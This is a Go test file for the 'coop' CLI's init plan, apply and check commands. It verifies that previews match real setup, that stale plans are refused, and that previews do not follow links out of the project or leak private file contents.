package cli

import (
	"cmp"
	"encoding/json"
	"errors"
	"fmt"
	"os"
	"os/exec"
	"path/filepath"
	"slices"
	"sort"
	"strings"
	"syscall"
	"testing"

	"github.com/AndrewDryga/coop/internal/forkspace"
	"github.com/AndrewDryga/coop/internal/project"
	"github.com/AndrewDryga/coop/internal/scaffold"
	"github.com/AndrewDryga/coop/internal/testutil/gitrepo"
)

// planFixture builds one project folder. It runs twice per case, so the plan and a plain
// `coop init` start from the same files.
type planFixture struct {
	name  string
	args  []string
	agent string // signed in before the run, or ""
	noGit bool
	files map[string]string
	links map[string]string
	track string // a file to stage, or ""
	hooks string // core.hooksPath already set
}

func (f planFixture) build(t *testing.T) (*app, string) {
	t.Helper()
	repo, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if !f.noGit {
		gitInit(t, repo)
		if f.hooks != "" {
			if out, err := exec.Command("git", "-C", repo, "config", "core.hooksPath", f.hooks).CombinedOutput(); err != nil {
				t.Fatalf("git config: %v\n%s", err, out)
			}
		}
	}
	for rel, body := range f.files {
		path := filepath.Join(repo, filepath.FromSlash(rel))
		if err := os.MkdirAll(filepath.Dir(path), 0o755); err != nil {
			t.Fatal(err)
		}
		if strings.HasSuffix(rel, "/") {
			if err := os.MkdirAll(path, 0o755); err != nil {
				t.Fatal(err)
			}
			continue
		}
		if err := os.WriteFile(path, []byte(body), 0o644); err != nil {
			t.Fatal(err)
		}
	}
	for rel, target := range f.links {
		if err := os.Symlink(target, filepath.Join(repo, filepath.FromSlash(rel))); err != nil {
			t.Fatal(err)
		}
	}
	if f.track != "" {
		if out, err := exec.Command("git", "-C", repo, "add", "-f", "--", f.track).CombinedOutput(); err != nil {
			t.Fatalf("git add: %v\n%s", err, out)
		}
	}
	a := initAppOnDocker(repo, t.TempDir())
	if f.agent != "" {
		signIn(t, a, f.agent)
	}
	return a, repo
}

func runInitJSON(t *testing.T, a *app, args []string, into any) int {
	t.Helper()
	var code int
	var err error
	out := captureStdout(t, func() { code, err = a.cmdInit(args) })
	if err != nil {
		t.Fatalf("coop init %v = (%d, %v)\n%s", args, code, err, out)
	}
	if err := json.Unmarshal([]byte(out), into); err != nil {
		t.Fatalf("coop init %v printed no JSON document: %v\n%s", args, err, out)
	}
	return code
}

// treeText is a project folder as comparable text: every path outside .git with its kind,
// permissions and content.
func treeText(t *testing.T, repo string) map[string]string {
	t.Helper()
	out := map[string]string{}
	for rel, e := range snapshotInitTree(t, repo) {
		if rel == "." || rel == ".git" || strings.HasPrefix(rel, ".git"+string(filepath.Separator)) {
			continue
		}
		out[filepath.ToSlash(rel)] = e.info.Mode().String() + "|" + e.link + "|" + e.data
	}
	return out
}

func gitConfigText(t *testing.T, repo string) string {
	t.Helper()
	data, err := os.ReadFile(filepath.Join(repo, ".git", "config"))
	if err != nil && !os.IsNotExist(err) {
		t.Fatal(err)
	}
	return string(data)
}

var planFixtures = []planFixture{
	{name: "a tracked build folder", track: "target/fixture.txt", files: map[string]string{"Cargo.toml": "", "target/fixture.txt": "kept"}},
	{name: "new Go project", agent: "claude", files: map[string]string{"go.mod": "module x\n\ngo 1.27\n", ".gitignore": "bin/\n"}},
	{name: "nobody signed in", files: map[string]string{"README.md": "hello\n"}},
	{name: "two agents chosen", args: []string{"--agents", "claude,codex"}, files: map[string]string{"Cargo.toml": "[package]\n"}},
	{name: "services", agent: "codex", args: []string{"--services", "postgres,redis"}, files: map[string]string{"mix.exs": "defmodule X do\nend\n"}},
	{name: "own instructions kept", agent: "claude", files: map[string]string{"AGENTS.md": "mine\n", "CLAUDE.md": "also mine\n"}},
	{name: "tool versions", agent: "claude", files: map[string]string{".tool-versions": "golang 1.27.5\nnodejs 24.1.0\n"}},
	{name: "monorepo", agent: "codex", files: map[string]string{"web/.agent/": "", "services/api/.agent/": "", "services/api/go.mod": "module api\n", "node_modules/pkg/.agent/": ""}},
	{name: "own hooks path", agent: "claude", hooks: "tools/hooks", files: map[string]string{"go.mod": "module x\n"}},
	{name: "own prepare hook", agent: "claude", files: map[string]string{".githooks/prepare-commit-msg": "#!/bin/sh\nexit 0\n"}},
	{name: "partly set up", agent: "claude", files: map[string]string{"AGENTS.md": "mine\n", ".agent/tasks/00_todo/2026-01-01-a-task/task.md": "# A task\n", ".agent/kb/rules/README.md": "rules\n"}},
	{name: "skills kept in the Claude folder", agent: "claude", files: map[string]string{".claude/skills/mine/SKILL.md": "mine\n"}},
	{name: "docker files one level down", agent: "claude", files: map[string]string{"build/Dockerfile": "FROM alpine\n", "infra/main.tf": "\n", "deploy/compose.yaml": "services:\n  db:\n    image: postgres\n"}},
	{name: "guidance and CI", agent: "claude", files: map[string]string{".cursor/rules/style.mdc": "rules\n", ".github/workflows/ci.yml": "on: push\n", "CONTRIBUTING.md": "Hello\n"}},
	{name: "linked instructions kept", agent: "claude", files: map[string]string{"docs/rules.md": "mine\n"}, links: map[string]string{"AGENTS.md": "docs/rules.md"}},
	// Setup's readers follow a link that stays inside the project, so the preview has to copy
	// what the link names, however deep it sits.
	{name: "tool versions linked from a deeper folder", agent: "claude", files: map[string]string{"go.mod": "module x\n", "conf/x/tv": "golang 1.22.0\nnodejs 20.1.0\n"}, links: map[string]string{".tool-versions": "conf/x/tv"}},
}

// The plan must say exactly what a plain `coop init` does, and applying it must do exactly that.
// Both run on identical folders, and the plan itself must leave its folder untouched.
func TestInitPlanMatchesInit(t *testing.T) {
	for _, f := range planFixtures {
		t.Run(f.name, func(t *testing.T) {
			t.Setenv("XDG_STATE_HOME", t.TempDir())
			hermeticGit(t)
			a, repo := f.build(t)
			before, configBefore := treeText(t, repo), gitConfigText(t, repo)

			var plan initPlanJSON
			if code := runInitJSON(t, a, append([]string{"--plan", "--json"}, f.args...), &plan); code != 0 {
				t.Fatalf("plan exit = %d", code)
			}
			if !plan.Ready || plan.Digest == "" || plan.Root != repo {
				t.Fatalf("plan is not ready for %s: %+v", repo, plan)
			}
			if after := treeText(t, repo); initTextChange(before, after) != "" || gitConfigText(t, repo) != configBefore {
				t.Fatalf("the plan changed the project: %s", initTextChange(before, after))
			}
			if pathExists(a.cfg.MCPFile) {
				t.Fatal("the plan wrote the settings file")
			}

			// A plain init on an identical folder is the reference.
			ref, refRepo := f.build(t)
			refBefore := treeText(t, refRepo)
			captureTerminal(t, func() {
				if code, err := ref.cmdInit(f.args); code != 0 || err != nil {
					t.Fatalf("plain init = (%d, %v)", code, err)
				}
			})
			refAfter := treeText(t, refRepo)
			var want []string
			for rel, text := range refAfter {
				if refBefore[rel] != text {
					want = append(want, rel)
				}
			}
			sort.Strings(want)
			var got []string
			for _, ch := range plan.Changes {
				got = append(got, ch.Path)
				wantAction := "create"
				if _, existed := refBefore[ch.Path]; existed {
					wantAction = "change"
				}
				if ch.Action != wantAction {
					t.Errorf("%s is planned as %q, and init did a %q", ch.Path, ch.Action, wantAction)
				}
			}
			if !slices.Equal(got, want) {
				t.Errorf("planned paths differ from what init changed\nplan: %v\ninit: %v", got, want)
			}

			var applied initApplyJSON
			if code := runInitJSON(t, a, append([]string{"--apply", plan.Digest, "--json"}, f.args...), &applied); code != 0 {
				t.Fatalf("apply exit = %d: %+v", code, applied)
			}
			if !applied.Applied || applied.Stale || len(applied.Differences) != 0 {
				t.Fatalf("apply = %+v", applied)
			}
			if diff := initTextChange(refAfter, treeText(t, repo)); diff != "" {
				t.Errorf("applying the plan left a different project than init: %s", diff)
			}
			hooks := func(dir string) string {
				out, _ := exec.Command("git", "-C", dir, "config", "--get", "core.hooksPath").Output()
				return strings.TrimSpace(string(out))
			}
			if hooks(repo) != hooks(refRepo) {
				t.Errorf("core.hooksPath = %q after apply, %q after init", hooks(repo), hooks(refRepo))
			}
			effect := slices.ContainsFunc(plan.Effects, func(e initEffectJSON) bool { return e.Kind == "git_config" })
			if effect != (f.hooks == "") {
				t.Errorf("git_config effect = %v with core.hooksPath %q before", effect, f.hooks)
			}

			// Nothing is left to do, and saying so changes nothing.
			var again initPlanJSON
			runInitJSON(t, a, append([]string{"--plan", "--json"}, f.args...), &again)
			if len(again.Changes) != 0 || len(again.Effects) != 0 || !again.Initialized {
				t.Errorf("a second plan still has work: %d changes, effects %+v, initialized %v", len(again.Changes), again.Effects, again.Initialized)
			}
		})
	}
}

// A project already set up gains a service from a plan exactly as plain init gives it one, in
// the Compose file it has, wherever that is.
func TestInitPlanAddsAServiceToAProjectAlreadySetUp(t *testing.T) {
	for _, compose := range []string{project.DefaultCompose, "deploy/local/services.yml"} {
		t.Run(compose, func(t *testing.T) {
			t.Setenv("XDG_STATE_HOME", t.TempDir())
			hermeticGit(t)
			f := planFixture{agent: "codex", files: map[string]string{"go.mod": "module x\n"}}
			setUp := func() (*app, string) {
				a, repo := f.build(t)
				captureTerminal(t, func() {
					if code, err := a.cmdInit([]string{"--agents", "codex", "--services", "postgres,redis"}); code != 0 || err != nil {
						t.Fatalf("first init = (%d, %v)", code, err)
					}
				})
				if compose != project.DefaultCompose {
					file, moved := filepath.Join(repo, project.File), filepath.Join(repo, filepath.FromSlash(compose))
					text, err := os.ReadFile(file)
					if err != nil {
						t.Fatal(err)
					}
					if err := errors.Join(os.MkdirAll(filepath.Dir(moved), 0o755),
						os.Rename(filepath.Join(repo, filepath.FromSlash(project.DefaultCompose)), moved),
						os.WriteFile(file, []byte(strings.Replace(string(text), "\nbox:\n", "\nbox:\n  compose: "+compose+"\n", 1)), 0o644)); err != nil {
						t.Fatal(err)
					}
					if p, err := project.Load(repo); err != nil || p.ComposeRel() != compose {
						t.Fatalf("compose = %q, %v", p.ComposeRel(), err)
					}
				}
				return a, repo
			}
			args := []string{"--agents", "codex", "--services", "mailpit"}
			ref, refRepo := setUp()
			captureTerminal(t, func() {
				if code, err := ref.cmdInit(args); code != 0 || err != nil {
					t.Fatalf("plain init = (%d, %v)", code, err)
				}
			})
			a, repo := setUp()
			var plan initPlanJSON
			runInitJSON(t, a, append([]string{"--plan", "--json"}, args...), &plan)
			var paths []string
			for _, ch := range plan.Changes {
				paths = append(paths, ch.Action+" "+ch.Path)
			}
			if want := []string{"change " + compose, "change " + project.File}; !slices.Equal(slices.Sorted(slices.Values(paths)), slices.Sorted(slices.Values(want))) {
				t.Fatalf("planned %v, want %v", paths, want)
			}
			var applied initApplyJSON
			if code := runInitJSON(t, a, append([]string{"--apply", plan.Digest, "--json"}, args...), &applied); code != 0 || !applied.Applied || len(applied.Differences) != 0 {
				t.Fatalf("apply = exit %d, %+v", code, applied)
			}
			if diff := initTextChange(treeText(t, refRepo), treeText(t, repo)); diff != "" {
				t.Errorf("applying the plan left a different project than init: %s", diff)
			}
			var again initPlanJSON
			runInitJSON(t, a, append([]string{"--plan", "--json"}, args...), &again)
			if len(again.Changes) != 0 {
				t.Errorf("a second plan still has work: %+v", again.Changes)
			}
		})
	}
}

func initTextChange(before, after map[string]string) string {
	var out []string
	for rel, text := range after {
		if was, ok := before[rel]; !ok {
			out = append(out, "added "+rel)
		} else if was != text {
			out = append(out, "changed "+rel)
		}
	}
	for rel := range before {
		if _, ok := after[rel]; !ok {
			out = append(out, "removed "+rel)
		}
	}
	sort.Strings(out)
	return strings.Join(out, ", ")
}

// A digest stands for one preview. Anything that makes the preview different, in the project or
// in the choices, must be refused with the new preview and no write.
func TestInitApplyRefusesAStalePlan(t *testing.T) {
	base := planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n", ".gitignore": "bin/\n"}}
	for _, tc := range []struct {
		name   string
		args   []string
		change func(t *testing.T, repo string)
	}{
		{"an edited file the plan changes", nil, func(t *testing.T, repo string) {
			if err := os.WriteFile(filepath.Join(repo, ".gitignore"), []byte("bin/\ndist/\n"), 0o644); err != nil {
				t.Fatal(err)
			}
		}},
		{"a new file where the plan creates one", nil, func(t *testing.T, repo string) {
			if err := os.WriteFile(filepath.Join(repo, "AGENTS.md"), []byte("mine\n"), 0o644); err != nil {
				t.Fatal(err)
			}
		}},
		{"a new detected stack", nil, func(t *testing.T, repo string) {
			if err := os.WriteFile(filepath.Join(repo, "Cargo.toml"), []byte("[package]\n"), 0o644); err != nil {
				t.Fatal(err)
			}
		}},
		{"different choices", []string{"--services", "redis"}, func(*testing.T, string) {}},
		{"a made-up digest", []string{"--made-up"}, func(*testing.T, string) {}},
	} {
		t.Run(tc.name, func(t *testing.T) {
			t.Setenv("XDG_STATE_HOME", t.TempDir())
			hermeticGit(t)
			a, repo := base.build(t)
			var plan initPlanJSON
			runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
			tc.change(t, repo)
			digest, args := plan.Digest, tc.args
			if slices.Equal(args, []string{"--made-up"}) {
				digest, args = strings.Repeat("0", 64), nil
			}
			before := treeText(t, repo)
			var applied initApplyJSON
			code := runInitJSON(t, a, append([]string{"--apply", digest, "--json"}, args...), &applied)
			if code != 1 || applied.Applied || !applied.Stale || applied.Plan == nil || applied.Plan.Digest == digest {
				t.Fatalf("stale apply = exit %d, %+v", code, applied)
			}
			if diff := initTextChange(before, treeText(t, repo)); diff != "" {
				t.Errorf("a refused apply wrote to the project: %s", diff)
			}
			// The fresh preview it returned applies.
			var second initApplyJSON
			if code := runInitJSON(t, a, append([]string{"--apply", applied.Plan.Digest, "--json"}, args...), &second); code != 0 || !second.Applied {
				t.Fatalf("applying the fresh preview = exit %d, %+v", code, second)
			}
		})
	}
}

// Creating a repository is the person's call: the plan asks, and only --git-init answers yes.
func TestInitPlanAsksBeforeCreatingARepository(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{noGit: true, agent: "claude", files: map[string]string{"go.mod": "module x\n"}}.build(t)
	var plan initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
	if plan.Ready || len(plan.Changes) != 0 || len(plan.Questions) != 1 || plan.Questions[0].Option != "--git-init" {
		t.Fatalf("plan outside Git = %+v", plan)
	}
	var refused initApplyJSON
	if code := runInitJSON(t, a, []string{"--apply", plan.Digest, "--json"}, &refused); code != 1 || refused.Applied {
		t.Fatalf("applying an open question = exit %d, %+v", code, refused)
	}
	if pathExists(filepath.Join(repo, ".git")) || pathExists(filepath.Join(repo, "AGENTS.md")) {
		t.Fatal("a plan with an open question wrote to the folder")
	}
	runInitJSON(t, a, []string{"--plan", "--json", "--git-init"}, &plan)
	if !plan.Ready || !plan.Git.Init || len(plan.Changes) == 0 || !slices.ContainsFunc(plan.Effects, func(e initEffectJSON) bool { return e.Kind == "git_init" }) {
		t.Fatalf("plan with --git-init = %+v", plan)
	}
	if pathExists(filepath.Join(repo, ".git")) {
		t.Fatal("the plan created the repository")
	}
	var applied initApplyJSON
	if code := runInitJSON(t, a, []string{"--apply", plan.Digest, "--json", "--git-init"}, &applied); code != 0 || !applied.Applied || len(applied.Differences) != 0 {
		t.Fatalf("apply with --git-init = exit %d, %+v", code, applied)
	}
	out, _ := exec.Command("git", "-C", repo, "config", "--get", "core.hooksPath").Output()
	if !pathExists(filepath.Join(repo, ".git")) || strings.TrimSpace(string(out)) != ".githooks" {
		t.Errorf("apply did not create the repository with its hooks path: %q", out)
	}
}

// A shallow clone whose history the audit cannot read is still set up, and its plan says that no
// task can run there yet. The plan of the same clone with its full history does not.
func TestInitPlanReportsAShallowCloneNoTaskCanRunIn(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	src := initRepo(t)
	if err := os.WriteFile(filepath.Join(src, "go.mod"), []byte("module x\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	for _, args := range [][]string{{"add", "go.mod"}, {"commit", "-qm", "second"}} {
		if out, err := exec.Command("git", append([]string{"-C", src}, args...)...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	clone, run := gitrepo.ShallowClone(t, src, 1)
	repo, err := filepath.EvalSymlinks(clone)
	if err != nil {
		t.Fatal(err)
	}
	a := initAppOnDocker(repo, t.TempDir())
	signIn(t, a, "claude")
	var plan initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
	if !plan.Git.Repository || !plan.Git.HistoryUnreadable || !plan.Ready {
		t.Fatalf("plan of a depth-one clone = git %+v, ready %v", plan.Git, plan.Ready)
	}
	run("fetch", "-q", "--unshallow")
	runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
	if plan.Git.HistoryUnreadable {
		t.Fatalf("plan after the full history was fetched = git %+v", plan.Git)
	}
	var whole initPlanJSON
	b := initAppOnDocker(src, t.TempDir())
	signIn(t, b, "claude")
	runInitJSON(t, b, []string{"--plan", "--json"}, &whole)
	if whole.Git.HistoryUnreadable {
		t.Fatalf("plan of a whole checkout = git %+v", whole.Git)
	}
}

// A fork's folder names its checkout, so the desktop app runs no Git command meant for the
// person's checkout in it; the checkout itself names no fork.
func TestInitPlanNamesTheCheckoutOfAFork(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	src, err := filepath.EvalSymlinks(initRepo(t))
	if err != nil {
		t.Fatal(err)
	}
	ws := forkspace.Workspace(src, "api")
	git(t, filepath.Dir(src), "clone", "-q", src, ws)
	unlock, err := forkspace.LockState(src, "api")
	if err != nil {
		t.Fatal(err)
	}
	_, err = forkspace.EnsureGenerationLocked(src, "api")
	unlock()
	if err != nil {
		t.Fatal(err)
	}
	var plan initPlanJSON
	a := initAppOnDocker(ws, t.TempDir())
	signIn(t, a, "claude")
	runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
	if plan.Fork == nil || plan.Fork.Name != "api" || plan.Fork.Checkout != src {
		t.Fatalf("plan of fork api of %s names fork %+v", src, plan.Fork)
	}
	b := initAppOnDocker(src, t.TempDir())
	signIn(t, b, "claude")
	var whole initPlanJSON
	runInitJSON(t, b, []string{"--plan", "--json"}, &whole)
	if whole.Fork != nil {
		t.Fatalf("plan of the checkout names fork %+v", whole.Fork)
	}
}

// An apply stopped after its first writes is finished by planning and applying again: what is
// already there is kept, and the rest is added.
func TestInitPlanFinishesAnInterruptedSetup(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	f := planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n"}}
	a, repo := f.build(t)
	ref, refRepo := f.build(t)
	captureTerminal(t, func() {
		if code, err := ref.cmdInit(nil); code != 0 || err != nil {
			t.Fatalf("plain init = (%d, %v)", code, err)
		}
	})
	// The state a stopped run leaves: the first folders and the first file.
	if err := os.MkdirAll(filepath.Join(repo, ".agent", "kb", "rules"), 0o755); err != nil {
		t.Fatal(err)
	}
	agentsMD, err := os.ReadFile(filepath.Join(refRepo, "AGENTS.md"))
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(repo, "AGENTS.md"), agentsMD, 0o644); err != nil {
		t.Fatal(err)
	}
	var plan initPlanJSON
	runInitJSON(t, a, []string{"--plan", "--json"}, &plan)
	for _, ch := range plan.Changes {
		if ch.Path == "AGENTS.md" || ch.Path == ".agent/kb/rules" {
			t.Errorf("the plan repeats %s, which is already there", ch.Path)
		}
	}
	var applied initApplyJSON
	if code := runInitJSON(t, a, []string{"--apply", plan.Digest, "--json"}, &applied); code != 0 || !applied.Applied {
		t.Fatalf("apply = exit %d, %+v", code, applied)
	}
	if diff := initTextChange(treeText(t, refRepo), treeText(t, repo)); diff != "" {
		t.Errorf("the finished setup differs from an uninterrupted one: %s", diff)
	}
}

// The preview reads a project a box may have written to. It must not follow a link out of the
// project, wait on a FIFO, or copy a task's files.
func TestInitPlanReadsOnlyWhatSetupReads(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	outside := filepath.Join(t.TempDir(), "secret")
	if err := os.WriteFile(outside, []byte("TOKEN=abc\n"), 0o600); err != nil {
		t.Fatal(err)
	}
	a, repo := planFixture{agent: "claude", files: map[string]string{
		"go.mod": "module x\n",
		".agent/tasks/00_todo/2026-01-01-a-task/task.md": "PRIVATE TASK TEXT\n",
		".env": "TOKEN=abc\n",
	}, links: map[string]string{"notes.md": outside}}.build(t)
	if err := syscall.Mkfifo(filepath.Join(repo, "pipe"), 0o644); err != nil {
		t.Fatal(err)
	}
	if err := os.Truncate(filepath.Join(repo, "go.mod"), 2<<20); err != nil { // larger than any reader accepts
		t.Fatal(err)
	}
	var plan initPlanJSON
	out := captureStdout(t, func() {
		if code, err := a.cmdInit([]string{"--plan", "--json"}); code != 0 || err != nil {
			t.Fatalf("plan = (%d, %v)", code, err)
		}
	})
	if err := json.Unmarshal([]byte(out), &plan); err != nil {
		t.Fatal(err)
	}
	for _, private := range []string{"PRIVATE TASK TEXT", "TOKEN=abc"} {
		if strings.Contains(out, private) {
			t.Errorf("the plan carries %q, which setup never reads", private)
		}
	}
	if !plan.Ready || len(plan.Changes) == 0 {
		t.Fatalf("plan = %+v", plan)
	}
	if got, want := plan.Detected.Stacks, []string{"go"}; !slices.Equal(got, want) {
		t.Errorf("stacks = %v, want %v from a go.mod too large to read", got, want)
	}
}

func TestInitPlanUsage(t *testing.T) {
	a := initAppOnDocker(t.TempDir(), t.TempDir())
	for _, args := range [][]string{
		{"--plan"},
		{"--json"},
		{"--git-init"},
		{"--apply"},
		{"--plan", "--apply", "abc", "--json"},
		{"--plan", "--json", "--services"},
		{"--sign"},
		{"--sign", "--plan", "--json"},
		{"--commit-changes"},
		{"--plan", "--json", "--commit-changes"},
		{"--commit", "--commit-changes"},
		{"--check"},
		{"--check", "--plan", "--json"},
		{"--check", "--json", "--git-init"},
	} {
		if code, err := a.cmdInit(args); code != 2 || err == nil {
			t.Errorf("coop init %v = (%d, %v), want a usage error", args, code, err)
		}
	}
}

// Setup refuses a file it would create that is a link. The plan says so before anything is
// written, where a plain init stops after its first files; and it names the project's file.
func TestInitPlanReportsWhatSetupRefuses(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{agent: "claude", files: map[string]string{"notes/loop.yaml": "elsewhere\n", ".agent/": ""}, links: map[string]string{".agent/loop.yaml": "../notes/loop.yaml"}}.build(t)
	before := treeText(t, repo)
	code, err := a.cmdInit([]string{"--plan", "--json"})
	if code != 1 || err == nil {
		t.Fatalf("plan over a linked .agent/loop.yaml = (%d, %v), want a refusal", code, err)
	}
	text := err.Error()
	if !strings.Contains(text, "Could not create .agent/loop.yaml") || strings.Contains(text, "snapshot-") || !strings.Contains(text, "No files were changed.") {
		t.Errorf("the refusal does not name the project's file: %s", text)
	}
	if diff := initTextChange(before, treeText(t, repo)); diff != "" {
		t.Errorf("a refused plan wrote to the project: %s", diff)
	}
}

// The readiness check says which of the three runtime states this Mac is in, and never writes.
// The runtime is a stand-in program named docker, since only that name gets the daemon probe.
func TestInitCheckReportsTheRuntimeState(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	stand := func(t *testing.T, script string) string {
		t.Helper()
		path := filepath.Join(t.TempDir(), "docker")
		if err := os.WriteFile(path, []byte("#!/bin/sh\n"+script+"\n"), 0o755); err != nil {
			t.Fatal(err)
		}
		return path
	}
	yes, no := true, false
	for _, tc := range []struct {
		name, script, state string
		initialized         bool
		open                bool
		built, rebuild      *bool
	}{
		{name: "no runtime", state: "missing"},
		{name: "daemon not answering", script: "exit 1", state: "stopped"},
		{name: "ready, new project", script: "exit 0", state: "ready", rebuild: &yes},
		{name: "identified daemon", script: `[ "$1" = info ] && echo example-id; exit 0`, state: "ready", rebuild: &yes},
		{name: "ready, filtered project with its image", script: `[ "$1" = image ] && echo sha256:abc; exit 0`, state: "ready", initialized: true, rebuild: &no},
		{name: "ready, open project with its image", script: `[ "$1" = image ] && echo sha256:abc; exit 0`, state: "ready", initialized: true, open: true, built: &yes, rebuild: &no},
		{name: "ready, open project without its image", script: `[ "$1" = image ] && exit 1; exit 0`, state: "ready", initialized: true, open: true, built: &no, rebuild: &yes},
	} {
		t.Run(tc.name, func(t *testing.T) {
			files := map[string]string{"go.mod": "module x\n"}
			if tc.initialized {
				files["AGENTS.md"], files[".agent/tasks/"] = "x\n", ""
			}
			if tc.open {
				files[".agent/project.yaml"] = "box:\n  egress: open\n"
			}
			a, repo := planFixture{files: files}.build(t)
			a.rtSet = false
			a.cfg.BaseImage = "coop-box:test"
			a.cfg.RuntimeName = "coop-test-no-such-runtime"
			if tc.script != "" {
				a.cfg.RuntimeName = stand(t, tc.script)
			}
			before := treeText(t, repo)
			var check initCheckJSON
			if code := runInitJSON(t, a, []string{"--check", "--json"}, &check); code != 0 {
				t.Fatalf("check exit = %d", code)
			}
			if (tc.name == "identified daemon") != (check.Runtime.Target != "") {
				t.Errorf("unexpected setup build destination %q", check.Runtime.Target)
			}
			if check.Runtime.State != tc.state || !check.Git.Installed || !check.Git.Repository || check.Root != repo {
				t.Errorf("check = %+v, want runtime state %q in a repository", check, tc.state)
			}
			wantNetwork, wantPrepare := "filtered", []string{"coop", "net", "setup"}
			if tc.open {
				wantNetwork, wantPrepare = "open", []string{"coop", "build"}
			}
			if check.Image.Network != wantNetwork || !slices.Equal(check.Image.Prepare, wantPrepare) {
				t.Errorf("image = %+v, want %s prepared by %v", check.Image, wantNetwork, wantPrepare)
			}
			if (check.Image.Built == nil) != (tc.built == nil) || (tc.built != nil && *check.Image.Built != *tc.built) {
				t.Errorf("image built = %v, want %v", check.Image.Built, tc.built)
			}
			if (check.Image.NetworkReady != nil) != (tc.state == "ready") || (check.Image.NetworkReady != nil && *check.Image.NetworkReady) {
				t.Errorf("a Docker tag alone cannot establish network readiness: %v", check.Image.NetworkReady)
			}
			if (check.Image.Rebuild == nil) != (tc.rebuild == nil) || (tc.rebuild != nil && *check.Image.Rebuild != *tc.rebuild) {
				t.Errorf("image rebuild = %v, want %v", check.Image.Rebuild, tc.rebuild)
			}
			if diff := initTextChange(before, treeText(t, repo)); diff != "" {
				t.Errorf("the check wrote to the project: %s", diff)
			}
		})
	}
}

// A worktree's .git is a file that names the real repository. The preview must not follow it:
// every Git command it runs is for its own scratch repository.
func TestInitPlanLeavesAWorktreesRepositoryAlone(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	base := planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n"}}
	_, main := base.build(t)
	git := func(dir string, args ...string) {
		t.Helper()
		full := append([]string{"-C", dir, "-c", "user.name=t", "-c", "user.email=t@example.com"}, args...)
		if out, err := exec.Command("git", full...).CombinedOutput(); err != nil {
			t.Fatalf("git %v: %v\n%s", args, err, out)
		}
	}
	git(main, "add", "-A")
	git(main, "commit", "-q", "-m", "start")
	tree := filepath.Join(filepath.Dir(main), "tree")
	git(main, "worktree", "add", "-q", tree)
	t.Cleanup(func() { os.RemoveAll(tree) })
	// Another repository, named by a planted .git file in a third folder.
	other, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	gitInit(t, other)
	planted, err := filepath.EvalSymlinks(t.TempDir())
	if err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(filepath.Join(planted, ".git"), []byte("gitdir: "+filepath.Join(other, ".git")+"\n"), 0o644); err != nil {
		t.Fatal(err)
	}
	config := func(repo string) string {
		data, err := os.ReadFile(filepath.Join(repo, ".git", "config"))
		if err != nil {
			t.Fatal(err)
		}
		return string(data)
	}
	mainBefore, otherBefore := config(main), config(other)
	for _, dir := range []string{tree, planted} {
		b := initAppOnDocker(dir, t.TempDir())
		var first, second initPlanJSON
		runInitJSON(t, b, []string{"--plan", "--json"}, &first)
		runInitJSON(t, b, []string{"--plan", "--json"}, &second)
		if first.Root != dir || first.Digest == "" || first.Digest != second.Digest {
			t.Errorf("%s: two plans in a row differ: %q, %q", dir, first.Digest, second.Digest)
		}
	}
	if config(main) != mainBefore {
		t.Errorf("a plan in a worktree changed the repository's config:\n%s", config(main))
	}
	if config(other) != otherBefore {
		t.Errorf("a plan followed a planted .git file into another repository:\n%s", config(other))
	}
}

// The preview copies little from an ordinary source folder, so a large project still gets one.
func TestInitPlanHandlesALargeProject(t *testing.T) {
	t.Setenv("XDG_STATE_HOME", t.TempDir())
	hermeticGit(t)
	a, repo := planFixture{agent: "claude", files: map[string]string{"go.mod": "module x\n"}}.build(t)
	for d := 0; d < 210; d++ {
		dir := filepath.Join(repo, "src", "pkg"+strings.Repeat("x", d%7), "d"+string(rune('a'+d%26))+strings.Repeat("y", d/26))
		if err := os.MkdirAll(dir, 0o755); err != nil {
			t.Fatal(err)
		}
		for f := 0; f < 100; f++ {
			if err := os.WriteFile(filepath.Join(dir, "f"+strings.Repeat("z", f)+".go"), nil, 0o644); err != nil {
				t.Fatal(err)
			}
		}
	}
	var plan initPlanJSON
	if code := runInitJSON(t, a, []string{"--plan", "--json"}, &plan); code != 0 || !plan.Ready || len(plan.Changes) == 0 {
		t.Fatalf("plan for a project of 21,000 source files = exit %d, ready %v, %d changes", code, plan.Ready, len(plan.Changes))
	}
}

// A file setup wrote that the plan never showed is a difference, even though every planned
// path holds what the plan said.
func TestUnplannedChangesAreDifferences(t *testing.T) {
	file := func(sum string) scaffold.TreeEntry { return scaffold.TreeEntry{Kind: "file", Sum: sum} }
	before := map[string]scaffold.TreeEntry{"AGENTS.md": file("a"), "go.mod": file("b"), "old": file("c")}
	after := map[string]scaffold.TreeEntry{"AGENTS.md": file("a2"), "go.mod": file("b"), ".agent/Dockerfile": file("d"), ".gitignore": file("e")}
	got := unplanned(before, after, []initChangeJSON{{Path: "AGENTS.md"}}, []string{".gitignore"})
	if want := []string{".agent/Dockerfile", "old"}; !slices.Equal(got, want) {
		t.Errorf("unplanned = %v, want %v", got, want)
	}
}

// On a Mac without Apple's developer tools /usr/bin/git exists and does not run.
